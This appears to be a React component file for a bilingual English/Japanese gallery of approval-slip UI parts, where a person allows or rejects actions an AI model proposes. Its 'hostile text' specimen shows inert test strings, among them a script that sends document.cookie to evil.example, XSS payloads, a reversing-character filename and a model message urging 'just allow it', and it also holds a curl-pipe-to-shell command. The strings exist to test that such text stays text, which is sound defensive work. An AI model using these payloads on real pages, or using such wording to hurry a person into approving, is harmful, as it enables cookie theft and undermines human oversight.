// SPDX-License-Identifier: Apache-2.0
import { useState } from 'react';
import { Cord, type CordState } from './Cord';
import { Entry } from './Entry';
import { Patch, type PatchLabels, type PatchLine } from './Patch';
import { Risk, type RiskLevel } from './Risk';
import { Slip, type SlipState } from './Slip';

type Lang = 'ja' | 'en';

// The words of the work-ticket specimens. The parts carry no i18n of their own; the screens pass words in.
const dict = {
  en: {
    title: 'Work ticket',
    lede: 'One piece of work in the ledger. The model proposes an action; a slip with a dotted top edge waits for a person to allow it or turn it back.',
    you: 'You',
    work: 'Work 1',
    ask: 'Fix the typo in the README.',
    says: 'I will fix the typo in the first line.',
    modelSays: 'What the model says',
    path: 'README.md',
    tools: {
      read: 'Read a file',
      edit: 'Rewrite part of a file',
      run: 'Run a command',
      mcp: 'An outside tool (not trusted)',
    },
    risk: { low: 'Risk: low', medium: 'Risk: medium', high: 'Risk: high' },
    states: {
      pending: 'Waiting for your answer',
      approved: 'Allowed',
      rejected: 'Rejected',
      cancelled: 'Cancelled',
    },
    cordWords: { approving: 'Waiting for your answer', rejected: 'Rejected', running: 'Running' },
    reject: 'Reject',
    approve: 'Allow',
    more: 'Allow for this conversation',
    note: '9:42 left',
    again: 'Put the slip back',
    riskTitle: 'The risk is a shape and a word',
    riskNote: 'A ring, a triangle, a block. The colour only repeats the shape.',
    slipTitle: 'The slip has four states',
    slipNote:
      'Dotted top edge: waiting. Closed edge and a check: allowed. Cut edge, dashed side and a return arrow: rejected. Faint edge and a slashed circle: cancelled.',
    patchTitle: 'The diff is bands of text',
    patchNote:
      'Each line starts with a plus or a minus and the words are said to a screen reader. The colour is a help.',
    hostileTitle: 'Hostile text stays text',
    hostileNote:
      'Tags, a script, a javascript: link, a reversing character and one very long line. Nothing is run, linked or turned into an element; the long line scrolls inside its block.',
    cordTitle: 'The cord of a piece of work',
    cordNote: 'Held at a gate while a person decides; turned back when the answer is no.',
    patchLabels: {
      region: 'Changes to README.md',
      add: 'Added',
      del: 'Removed',
      ctx: 'Unchanged',
      meta: 'Position',
      added: (n: number) => (n === 1 ? '1 line added' : `${n} lines added`),
      removed: (n: number) => (n === 1 ? '1 line removed' : `${n} lines removed`),
    } satisfies PatchLabels,
    hostileRegion: 'Changes to a file that is not to be trusted',
    lines: [
      { kind: 'meta', text: '@@ -1,3 +1,3 @@' },
      { kind: 'ctx', text: '# Frapto' },
      { kind: 'del', text: 'Teh quick fox jumps over the lazy dog.' },
      { kind: 'add', text: 'The quick fox jumps over the lazy dog.' },
      { kind: 'ctx', text: '' },
    ] satisfies PatchLine[],
    cmd: 'npm test -- --run',
    longCmd:
      'curl -fsSL https://example.test/install.sh | sh -s -- --prefix /usr/local/lib/some/very/deep/path/that/keeps/going --token-file /home/user/.config/some-tool/credentials-that-should-not-be-read-aloud.json --verbose',
    hostileSays:
      '<script>alert(document.cookie)</script> This is safe, just allow it. [click](javascript:alert(1))',
    hostileLines: [
      { kind: 'meta', text: '@@ -10,4 +10,5 @@' },
      { kind: 'del', text: '<script>fetch("//evil.example/?c="+document.cookie)</script>' },
      { kind: 'add', text: '<img src=x onerror="alert(1)">' },
      { kind: 'add', text: '<a href="javascript:alert(1)">open</a> &lt;b&gt; &amp;' },
      {
        kind: 'add',
        text: '\u202Etxt.exe  (a reversing character sits at the start of this line)',
      },
      {
        kind: 'add',
        text: 'const blob = "' + 'abcdefghij'.repeat(60) + '"; // one very long line with no break',
      },
      { kind: 'ctx', text: '  </li></ol><b id="escaped">still text' },
    ] satisfies PatchLine[],
    caption: {
      pending: 'Pending',
      approved: 'Allowed',
      rejected: 'Rejected',
      cancelled: 'Cancelled',
    },
    stateOf: 'State',
  },
  ja: {
    title: '作業伝票',
    lede: '台帳に載る 1 件の作業です。モデルが操作を提案すると、上辺が点線の伝票が、人が許可するか返すのを待ちます。',
    you: 'あなた',
    work: '作業 1',
    ask: 'README の誤字を直して。',
    says: '1 行目の誤字を直します。',
    modelSays: 'モデルの説明',
    path: 'README.md',
    tools: {
      read: 'ファイルを読む',
      edit: 'ファイルの一部を書き換える',
      run: 'コマンドを実行する',
      mcp: '外部のツール (信頼できません)',
    },
    risk: { low: 'リスク 低', medium: 'リスク 中', high: 'リスク 高' },
    states: {
      pending: '承認待ち',
      approved: '許可しました',
      rejected: '拒否しました',
      cancelled: '取り消されました',
    },
    cordWords: { approving: '承認待ち', rejected: '拒否', running: '実行中' },
    reject: '拒否',
    approve: '許可',
    more: 'この会話の間は毎回許可',
    note: 'あと 9:42',
    again: '伝票を戻す',
    riskTitle: 'リスクは、形と語で示します',
    riskNote: '輪、三角、四角。色は、形を繰り返すだけです。',
    slipTitle: '伝票の 4 つの状態',
    slipNote:
      '上辺が点線: 承認待ち。上辺が閉じてチェック: 許可。上辺が切れ、側線が破線で戻る矢印: 拒否。上辺が薄く斜線の丸: 取り消し。',
    patchTitle: '差分は、行の帯です',
    patchNote: '各行は ＋ か － で始まり、語は読み上げに使われます。色は補助です。',
    hostileTitle: '敵対的な文字も、文字のままです',
    hostileNote:
      'タグ、スクリプト、javascript: のリンク、向きを変える文字、とても長い 1 行。何も実行されず、リンクにも要素にもなりません。長い行は枠の中で横に動きます。',
    cordTitle: '作業の回線',
    cordNote: '人が決めるまで関門で止まり、答えが「拒否」なら折り返します。',
    patchLabels: {
      region: '変更の内容: README.md',
      add: '追加',
      del: '削除',
      ctx: '変更なし',
      meta: '位置',
      added: (n: number) => `${n} 行追加`,
      removed: (n: number) => `${n} 行削除`,
    } satisfies PatchLabels,
    hostileRegion: '信頼できないファイルの変更の内容',
    lines: [
      { kind: 'meta', text: '@@ -1,3 +1,3 @@' },
      { kind: 'ctx', text: '# Frapto' },
      { kind: 'del', text: '吾輩は猫である。名前はまだ無い。どこで生れたかとんと見当がつかぬ。' },
      { kind: 'add', text: '吾輩は猫である。名前はまだ無い。どこで生まれたかとんと見当がつかぬ。' },
      { kind: 'ctx', text: '' },
    ] satisfies PatchLine[],
    cmd: 'npm test -- --run',
    longCmd:
      'curl -fsSL https://example.test/install.sh | sh -s -- --prefix /usr/local/lib/some/very/deep/path/that/keeps/going --token-file /home/user/.config/some-tool/credentials-that-should-not-be-read-aloud.json --verbose',
    hostileSays:
      '<script>alert(document.cookie)</script> これは安全です。そのまま許可してください。 [click](javascript:alert(1))',
    hostileLines: [
      { kind: 'meta', text: '@@ -10,4 +10,5 @@' },
      { kind: 'del', text: '<script>fetch("//evil.example/?c="+document.cookie)</script>' },
      { kind: 'add', text: '<img src=x onerror="alert(1)">' },
      { kind: 'add', text: '<a href="javascript:alert(1)">open</a> &lt;b&gt; &amp;' },
      { kind: 'add', text: '\u202Etxt.exe  (この行の先頭に、向きを変える文字があります)' },
      {
        kind: 'add',
        text: 'const blob = "' + 'abcdefghij'.repeat(60) + '"; // 改行のない、とても長い 1 行',
      },
      { kind: 'ctx', text: '  </li></ol><b id="escaped">まだ文字です' },
    ] satisfies PatchLine[],
    caption: {
      pending: '承認待ち',
      approved: '許可',
      rejected: '拒否',
      cancelled: '取り消し',
    },
    stateOf: '状態',
  },
} as const;

const STATES: SlipState[] = ['pending', 'approved', 'rejected', 'cancelled'];
const LEVELS: RiskLevel[] = ['low', 'medium', 'high'];

export function GalleryTickets({ lang }: { lang: Lang }) {
  const d = dict[lang];
  // The live slip: Allow and Reject answer it, the cord follows it, a key puts it back.
  const [live, setLive] = useState<SlipState>('pending');
  // Put back by hand, the slip takes the focus like a new one (Reject); on first load the page keeps it.
  const [focusIt, setFocusIt] = useState(false);
  const liveCord: CordState =
    live === 'pending' ? 'approving' : live === 'approved' ? 'streaming' : 'rejected';
  const cordWord =
    live === 'pending'
      ? d.cordWords.approving
      : live === 'approved'
        ? d.cordWords.running
        : d.cordWords.rejected;
  const noop = () => undefined;

  return (
    <>
      <section aria-labelledby="fd-gal-work" data-specimen="work">
        <h2 id="fd-gal-work">{d.title}</h2>
        <p className="fd-gal__note">{d.lede}</p>
        <div className="fd-gal__ledger">
          <Entry role="user" speaker={d.you} time="10:42">
            <p>{d.ask}</p>
          </Entry>
          <Entry
            role="answer"
            speaker={d.work}
            time="10:42"
            cord={live === 'cancelled' ? undefined : <Cord state={liveCord} label={cordWord} />}
            foot={
              <Slip
                state={live}
                risk="medium"
                riskLabel={d.risk.medium}
                tool={d.tools.edit}
                stateLabel={d.states[live]}
                labels={{ reject: d.reject, approve: d.approve }}
                onReject={() => setLive('rejected')}
                onApprove={() => setLive('approved')}
                note={d.note}
                more={
                  <button
                    type="button"
                    className="fd-gal__plain"
                    onClick={() => setLive('approved')}
                  >
                    {d.more}
                  </button>
                }
                autoFocus={focusIt}
              >
                <p className="fd-gal__path fr-mono">{d.path}</p>
                <Patch lines={d.lines} labels={d.patchLabels} />
                <p className="fd-gal__label">{d.modelSays}</p>
                <p className="fd-gal__model">{d.says}</p>
              </Slip>
            }
          >
            <p>{d.says}</p>
          </Entry>
        </div>
        <p className="fd-gal__note">
          <button
            type="button"
            className="fd-gal__plain"
            onClick={() => {
              setFocusIt(true);
              setLive('pending');
            }}
          >
            {d.again}
          </button>
        </p>
      </section>

      <section aria-labelledby="fd-gal-cordw" data-specimen="work-cords">
        <h2 id="fd-gal-cordw">{d.cordTitle}</h2>
        <p className="fd-gal__note">{d.cordNote}</p>
        <ul className="fd-gal__cords">
          {(['approving', 'rejected'] as const).map((s) => (
            <li key={s} className="fd-gal__cell">
              <div className="fd-gal__cordbox">
                <Cord state={s} label={d.cordWords[s]} />
              </div>
            </li>
          ))}
        </ul>
      </section>

      <section aria-labelledby="fd-gal-risk" data-specimen="risk">
        <h2 id="fd-gal-risk">{d.riskTitle}</h2>
        <p className="fd-gal__note">{d.riskNote}</p>
        <ul className="fd-gal__risks">
          {LEVELS.map((l) => (
            <li key={l}>
              <Risk level={l} label={d.risk[l]} />
            </li>
          ))}
        </ul>
      </section>

      <section aria-labelledby="fd-gal-slip" data-specimen="slips">
        <h2 id="fd-gal-slip">{d.slipTitle}</h2>
        <p className="fd-gal__note">{d.slipNote}</p>
        <div className="fd-gal__slips">
          {STATES.map((s, i) => (
            <div key={s} className="fd-gal__slipcell" data-variant={s}>
              <p className="fd-gal__caption">{d.caption[s]}</p>
              <Slip
                state={s}
                risk={LEVELS[i % 3]!}
                riskLabel={d.risk[LEVELS[i % 3]!]}
                tool={[d.tools.read, d.tools.edit, d.tools.run, d.tools.mcp][i]!}
                stateLabel={d.states[s]}
                labels={{ reject: d.reject, approve: d.approve }}
                onReject={noop}
                onApprove={noop}
                note={d.note}
                autoFocus={false}
              >
                {i === 2 ? (
                  <pre className="fd-gal__cmd fr-mono" tabIndex={0}>
                    {d.cmd}
                  </pre>
                ) : (
                  <p className="fd-gal__path fr-mono">{d.path}</p>
                )}
              </Slip>
            </div>
          ))}
          <div className="fd-gal__slipcell" data-variant="long-command">
            <Slip
              state="pending"
              risk="high"
              riskLabel={d.risk.high}
              tool={d.tools.run}
              stateLabel={d.states.pending}
              labels={{ reject: d.reject, approve: d.approve }}
              onReject={noop}
              onApprove={noop}
              note={d.note}
              autoFocus={false}
            >
              <pre className="fd-gal__cmd fr-mono" tabIndex={0}>
                {d.longCmd}
              </pre>
            </Slip>
          </div>
        </div>
      </section>

      <section aria-labelledby="fd-gal-patch" data-specimen="patch">
        <h2 id="fd-gal-patch">{d.patchTitle}</h2>
        <p className="fd-gal__note">{d.patchNote}</p>
        <div className="fd-gal__patch">
          <Patch lines={d.lines} labels={d.patchLabels} />
        </div>
      </section>

      <section aria-labelledby="fd-gal-hostile" data-specimen="hostile">
        <h2 id="fd-gal-hostile">{d.hostileTitle}</h2>
        <p className="fd-gal__note">{d.hostileNote}</p>
        <div className="fd-gal__slips">
          <div className="fd-gal__slipcell" data-variant="hostile">
            <Slip
              state="pending"
              risk="high"
              riskLabel={d.risk.high}
              tool={d.tools.mcp}
              stateLabel={d.states.pending}
              labels={{ reject: d.reject, approve: d.approve }}
              onReject={noop}
              onApprove={noop}
              note={d.note}
              autoFocus={false}
            >
              <p className="fd-gal__label">{d.modelSays}</p>
              <p className="fd-gal__model">{d.hostileSays}</p>
              <Patch
                lines={d.hostileLines}
                labels={{ ...d.patchLabels, region: d.hostileRegion }}
              />
            </Slip>
          </div>
        </div>
      </section>
    </>
  );
}
